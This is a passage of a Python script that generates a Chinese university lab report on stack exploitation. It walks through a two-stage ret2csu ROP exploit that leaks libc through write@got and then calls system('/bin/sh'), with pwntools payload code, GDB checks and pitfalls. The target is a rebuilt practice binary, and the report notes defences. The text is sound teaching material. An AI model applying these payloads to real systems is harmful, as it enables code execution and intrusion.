    r.code(
        """stage1  = b"A" * 72
stage1 += p64(csu_pop)
stage1 += p64(0) + p64(1) + p64(1) + p64(write_got) + p64(8) + p64(write_got)
stage1 += p64(csu_call) + p64(0) * 7 + p64(main)
p.sendline(stage1)
leak = p.recvn(8)
libc_base = u64(leak) - libc.symbols["write"]"""
    )
    r.h2("9.5  第二阶段：gets 写入 /bin/sh，再调用 system")
    r.p(
        "返回 main 后，程序再次进入 vuln，可以发送第二段 payload。此时已经知道 libc 基址，"
        "计算出 system 地址。用 pop rdi 把 bss 放入 rdi，调用 gets 读取下一行 /bin/sh 写入 bss；"
        "再次 pop rdi 把 bss 放入 rdi，最后跳到 system。"
    )
    r.code(
        """bss = e.symbols["bss"]
system = libc_base + libc.symbols["system"]
stage2  = b"A" * 72
stage2 += p64(pop_rdi) + p64(bss)
stage2 += p64(gets_plt)
stage2 += p64(pop_rdi) + p64(bss)
stage2 += p64(system)
p.sendline(stage2)
p.sendline(b"/bin/sh")"""
    )
    r.p(
        "第二阶段的栈布局是：vuln 返回到第一个 pop rdi；pop 出 bss 后 ret 到 gets；gets 读取第二行；"
        "gets 返回到第二个 pop rdi；pop 出 bss 后 ret 到 system；system 的参数是 bss。"
        "这里没有在 system 前额外放 ret gadget，因为当前栈对齐恰好满足要求；"
        "如果换一个编译器或入口，可能需要用 ret 调整 16 字节对齐。"
    )
    r.h2("9.6  运行结果与偏移计算")
    r.figure("07_ret2csu.png", "图 9-1  ret2csu 两阶段利用：泄露 libc 并调用 system")
    r.p(
        "图中第一阶段输出 write 的真实地址，脚本用 libc 中 write 偏移 0x11c7f0 计算基址，"
        "再加上 system 偏移 0x58750，得到 system 的实际地址；第二阶段把 /bin/sh 写入 bss 后执行 system，"
        "成功打印 __PWNED__ 和 id。两次运行中 libc 基址不同，但利用均成功，说明 ASLR 被正确绕过。"
    )
    r.p(
        "ret2csu 的难点不在 payload 长度，而在 gadget 语义和栈布局："
        "第一段 csu_pop 与第二段 csu_call 之间的 6 个值必须与寄存器一一对应；"
        "csu_call 末尾的 add rsp,8 和 6 次 pop 必须用 7 个占位值填满；"
        "rbp 必须等于 rbx+1，否则会重复调用；r15 必须指向一个“存放函数指针的地址”，而不是函数本身。"
        "这些细节在调试时可以通过在 csu_call 下断点、查看 rdi/rsi/rdx/r15 来验证。"
    )
    r.h2("9.7  与课堂 ret2libc 的对比")
    r.p(
        "ret2libc1/2/3 是 32 位 cdecl，参数直接排在栈上；ret2csu 是 64 位，参数必须进寄存器，"
        "所以需要 csu gadget。ret2libc3 的泄露目标是 write@got，ret2csu 第一阶段也调用 write@got，"
        "但后者不是直接用 write@plt，而是通过 csu 的间接 call 设置 rdx，这正是 64 位 ROP 的典型差异。"
        "从防御角度看，Full RELRO、Canary、PIE 和 CET 都会增加此类利用难度；"
        "本题保留 Partial RELRO/No PIE，是为了聚焦 csu 技术本身。"
    )
    r.h2("9.8  调试记录与常见坑")
    r.p(
        "实际调试时，可以在 csu_call 的 mov 指令处下断点，观察寄存器是否符合预期。"
        "下面的命令用于检查第一阶段 csu 调用 write 前的 rdi/rsi/rdx，以及 r15 是否指向 GOT 项："
    )
    r.code(
        """gdb -q ./bin/ret2csu
(gdb) b *0x4011b3
(gdb) run < stage1.bin
(gdb) info registers rbx rbp r12 r13 r14 r15 rdi rsi rdx
# rdi=1, rsi=write@got, rdx=8, r15=write@got
(gdb) x/gx $r15
# 输出 libc 中 write 的真实地址"""
    )
    for text in (
        "占位 qword 数量：csu_call 末尾是 add rsp,8 加 6 次 pop，共消耗 7 个 qword；少一个就会把 main 吃掉，ret 到 0。",
        "r15 的含义：它必须指向“保存函数指针的内存”，即 write@got；如果直接填 write 的函数地址，call [r15] 会把代码当指针解引用。",
        "循环条件：rbp 必须等于 rbx+1。若 rbp=0、rbx=0，会反复执行 csu_call；若 rbp 很大，会继续用后面的栈数据调用，通常崩溃。",
        "栈对齐：64 位 System V 要求调用 system 前 16 字节对齐；本题在第二阶段直接进入 system 恰好对齐，若换环境后在 do_system 崩溃，可在 system 前增删一个 ret gadget。",
        "泄露长度：write 返回 8 字节地址，必须 recvn(8)；只读 4 字节会把高 32 位丢掉，libc_base 计算错误。",
        "编译器差异：旧版 GCC 的 __libc_csu_init 地址可用 objdump -d 查找；新版 GCC 已删除该函数，本实验用 csu.S 显式提供等价指令。",
    ):
        r.bullet(text)
    r.p(
        "另一种思路是寻找 pop rdi; ret、pop rsi; pop r15; ret 等 gadget，直接用 PLT 调用 write/gets；"
        "但当二进制缺少 pop rdx 且没有合适的 ret2plt 链时，csu 是最稳定的选择。"
        "本题的 csu 版本比普通 ret2libc 多了寄存器搬运和 7 个占位 qword，"
        "但一旦理解两段 gadget 的分工，payload 结构就很固定。"
    )

    # ---------------- 10 ----------------
    r.h1("10  总结与方法论")
    r.h2("10.1  完成情况")
    r.p(
        "本实验完成 7 道题：6 道课堂例题全部复现，另完成 CTF-wiki 中级 ret2csu。"
        "全部 exploit 均在 Ubuntu 24.04 / glibc 2.39 / pwntools 4.12 环境实际执行，"
        "统一用 echo __PWNED__; id; exit 验证 shell，7/7 成功。"
    )
    r.h2("10.2  方法总结")
    for text in (
        "先 checksec 判断保护组合，再决定是代码复用、注入 shellcode、系统调用还是 libc 利用。",
        "32 位 cdecl 的参数在栈上，返回地址之后直接排参数；64 位 System V 的参数在寄存器，需要 pop/csu gadget。",
        "ASLR 题目必须分两阶段：先用 write/puts 泄露 GOT，再返回入口重新触发漏洞，最后 system。",
        "偏移优先由反汇编的 ebp/rbp 计算，再用 cyclic 崩溃验证；两者互相印证，避免只靠猜测。",
        "payload 中的伪返回地址、占位 qword、栈对齐都需要在 GDB 中检查；成功 shell 输出是最可靠的验收标准。",
    ):
        r.bullet(text)
    r.h2("10.3  不足与改进")
    r.p(
        "本实验的靶程序是为了在缺少课程附件的情况下可重复验证而重建的，和课堂原始二进制的地址不完全相同；"
        "如果使用原始 ELF，需重新计算偏移和 gadget。ret2shellcode 使用固定 RWX 映射，"
        "是为了稳定演示，不代表真实程序通常具备该条件。ret2csu 的 csu 序列由汇编显式提供，"
        "是为了绕开 GCC 13 不再生成 __libc_csu_init 的环境差异；在旧版 GCC 上可直接使用真实函数。"
        "后续可进一步尝试 SROP、ret2dlresolve、BROP 等高级技术，并在 Full RELRO/PIE/Canary 下研究绕过。"
    )

    # ---------------- appendix ----------------
    r.h1("附录 A  构建、运行与提交说明")
    r.h2("A.1  环境")
    r.p(
        "Windows 11 + WSL2 Ubuntu 24.04；Linux 6.18；glibc 2.39；GCC 13.3；Python 3.12；pwntools 4.12。"
        "32 位题目需要 gcc-multilib 和 libc6-dev-i386；ret2csu 为 64 位。"
    )
    r.h2("A.2  构建与复现")
    r.code(
        """sudo apt install gcc-multilib libc6-dev-i386 python3-pwntools python3-ropgadget
cd 李柏谚_202649210129022_ex2A_src
./build.sh
cd exp
python3 run_all.py     # 7/7 exploits succeeded"""
    )
    r.p(
        "build.sh 会编译 bin/ 下的 7 个 ELF，并把 32/64 位 libc 复制到 lib32/lib64；"
        "run_all.py 会逐个运行 exploit，把输出写入 artifacts/exp_*.log。"
        "所有地址和偏移均与当前 bin/ 中的二进制对应；若重新编译，地址可能因编译器版本变化，需重新核对。"
    )
    r.h2("A.3  Git 与提交")
    r.p(f"代码仓库：{GIT_URL}。源码、build.sh、exploit、artifacts 和报告生成脚本均在该仓库的 实验2/ 目录下。")
    r.p(
        "提交目录遵循课程命名：李柏谚_202649210129022_EX2A/ 下包含 "
        "李柏谚_202649210129022_ex2A_src/、李柏谚_202649210129022_ex2A_report.docx（或 PDF）。"
        "按课程要求使用 ZIP，不使用 rar/7zip，不加密；课程说明无需 README，构建与运行说明已放在本附录。"
    )
    r.h2("A.4  证据文件")
    r.table(
        ["文件", "内容"],
        [["artifacts/checksec.txt", "7 个 ELF 的保护检查原始输出"],
         ["artifacts/environment.txt", "内核、GCC、Python、pwntools、libc 路径"],
         ["artifacts/metadata.txt", "libc 的 system/write//bin/sh 偏移"],
         ["artifacts/exp_*.log", "每个 exploit 的实际运行输出"],
         ["artifacts/img/*.png", "报告中的终端截图"],
         ["artifacts/run_all.log", "7 道题汇总运行结果"]],
        widths=[6.0, 8.5],
    )
    return r


def main() -> int:
    r = build()
    r.doc.save(str(OUT))
    print("wrote", OUT, OUT.stat().st_size, "bytes")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
